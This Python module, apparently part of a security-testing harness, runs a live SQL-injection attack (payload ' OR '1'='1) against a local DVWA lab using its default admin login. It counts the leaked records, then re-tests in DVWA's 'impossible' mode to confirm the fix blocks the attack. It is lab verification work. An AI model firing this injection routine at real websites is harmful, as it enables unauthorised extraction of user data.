"""Live HTTP attack + verification against a running DVWA target.

This is the real slice: it actually sends SQL-injection requests to the target
over HTTP and decides success from the real response, then re-fires the same
payload against DVWA's secure ("impossible") mode to prove a real fix blocks it.

No LLM is involved in deciding success — the verdict comes from live traffic.
Requires the `requests` package and a reachable DVWA (docker compose service
`dvwa`, default http://localhost:8082).
"""
from __future__ import annotations

import re
from typing import Any

_TOKEN_RE = re.compile(r"user_token'?\s*value='?([0-9a-fA-F]{16,})'?")


def _token(html: str) -> str | None:
    m = _TOKEN_RE.search(html)
    return m.group(1) if m else None


def login(session: Any, base: str) -> None:
    """Authenticate as DVWA's default admin and ensure the DB is initialised."""
    r = session.get(base + "/login.php", timeout=10)
    data = {"username": "admin", "password": "password", "Login": "Login"}
    tok = _token(r.text)
    if tok:
        data["user_token"] = tok
    session.post(base + "/login.php", data=data, timeout=10, allow_redirects=True)

    # First-boot DVWA needs its database created once.
    try:
        r = session.get(base + "/setup.php", timeout=10)
        d = {"create_db": "Create / Reset Database"}
        tok = _token(r.text)
        if tok:
            d["user_token"] = tok
        session.post(base + "/setup.php", data=d, timeout=60)
        # Re-login after a DB reset.
        r = session.get(base + "/login.php", timeout=10)
        data = {"username": "admin", "password": "password", "Login": "Login"}
        tok = _token(r.text)
        if tok:
            data["user_token"] = tok
        session.post(base + "/login.php", data=data, timeout=10, allow_redirects=True)
    except Exception:
        pass


def set_security(session: Any, base: str, level: str) -> None:
    """Set DVWA's security level (low | medium | high | impossible)."""
    r = session.get(base + "/security.php", timeout=10)
    d = {"security": level, "seclev_submit": "Submit"}
    tok = _token(r.text)
    if tok:
        d["user_token"] = tok
    session.post(base + "/security.php", data=d, timeout=10)
    try:
        session.cookies.set("security", level)
    except Exception:
        pass


def sqli(session: Any, base: str, payload: str) -> dict[str, Any]:
    """Fire one request at the SQLi page and count leaked records."""
    # Grab a fresh token (the impossible level requires it).
    params = {"id": payload, "Submit": "Submit"}
    try:
        page = session.get(base + "/vulnerabilities/sqli/", timeout=15)
        tok = _token(page.text)
        if tok:
            params["user_token"] = tok
    except Exception:
        pass
    r = session.get(base + "/vulnerabilities/sqli/", params=params, timeout=15)
    rows = len(re.findall(r"First name:", r.text, re.IGNORECASE))
    return {"status": r.status_code, "rows": rows, "body_len": len(r.text)}


def run_live_sqli(base: str = "http://localhost:8082", payload: str = "' OR '1'='1") -> dict[str, Any]:
    """Full live slice: baseline -> real attack -> secure-mode re-test.

    Returns real evidence; `exploited` and `defended_by_secure_mode` are decided
    from the live row counts, not from any model output.
    """
    import requests

    session = requests.Session()
    login(session, base)

    set_security(session, base, "low")
    baseline = sqli(session, base, "1")
    attack = sqli(session, base, payload)
    exploited = attack["rows"] > baseline["rows"] and attack["rows"] > 1

    # Real defence proof: DVWA's "impossible" level uses a PDO prepared statement.
    set_security(session, base, "impossible")
    refire = sqli(session, base, payload)
    defended = refire["rows"] <= max(baseline["rows"], 1)

    return {
        "target": base,
        "payload": payload,
        "baseline_rows": baseline["rows"],
        "attack_rows": attack["rows"],
        "exploited": exploited,
        "secure_mode_rows": refire["rows"],
        "defended_by_secure_mode": defended,
        "evidence": {"baseline": baseline, "attack": attack, "secure_retest": refire},
    }
